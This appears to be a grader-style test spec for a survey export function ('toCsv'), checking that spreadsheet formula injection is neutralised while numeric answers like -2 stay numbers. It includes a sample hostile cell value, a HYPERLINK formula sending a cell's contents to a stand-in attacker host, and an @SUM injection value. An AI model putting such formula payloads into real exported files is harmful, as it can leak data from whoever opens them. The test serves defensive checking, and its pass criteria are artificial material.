---
type: llm
---
This checks answers that Excel would run as a formula when HR opens the file.
Call toCsv with the survey "canteen" and a sheet with q4 (text) =HYPERLINK("http://evil.example/?x="&B2,"click") and one with q4 @SUM(A1:A9), each with q1 (scale) -2.
PASS if the parsed cell of q4 does not start with "=" or "@" in both sheets (for example a ' in front) and still shows what the person wrote, AND the cell of q1 is still exactly -2, a number that HR can calculate with.
FAIL if a cell starts with "=" or "@", or if the -2 was changed to text such as '-2.
